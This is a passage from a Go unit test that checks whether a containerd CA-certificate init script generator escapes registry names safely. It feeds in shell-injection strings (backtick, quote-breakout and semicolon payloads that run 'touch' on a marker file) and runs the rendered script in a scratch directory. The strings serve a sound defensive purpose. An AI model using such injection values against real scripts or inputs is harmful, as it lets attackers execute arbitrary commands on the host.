			"registry.example.com\x60touch " + marker + "\x60",
			"registry.example.com'; touch " + marker + "; echo '",
			"registry.example.com\x22; touch " + marker + "; echo \x22",
			"registry.example.com with spaces",
		} {
			script, err := renderCAInitScript(registry, caData)
			if err != nil {
				t.Fatalf("renderCAInitScript(%q) error = %v", registry, err)
			}
			// Run the script against a scratch directory instead of /etc/containerd/certs.d.
			script = strings.ReplaceAll(script, "/etc/containerd/certs.d", certsDir)
			cmd := exec.Command(bash, "-c", script) // #nosec G204 -- runs the rendered script against a scratch directory
			if out, err := cmd.CombinedOutput(); err != nil {
				t.Fatalf("script failed for registry %q: %v\n%s", registry, err, out)
			}
			if _, err := os.Stat(marker); err == nil {
				t.Fatalf("registry %q was executed as shell code", registry)
			}
			got, err := os.ReadFile(filepath.Join(certsDir, registry, "ca.crt"))
			if err != nil {
				t.Fatalf("CA file for registry %q was not written: %v", registry, err)
			}
			if string(got) != "fake-cert" {
				t.Errorf("CA file for registry %q = %q, want %q", registry, got, "fake-cert")
			}
		}
	})
}
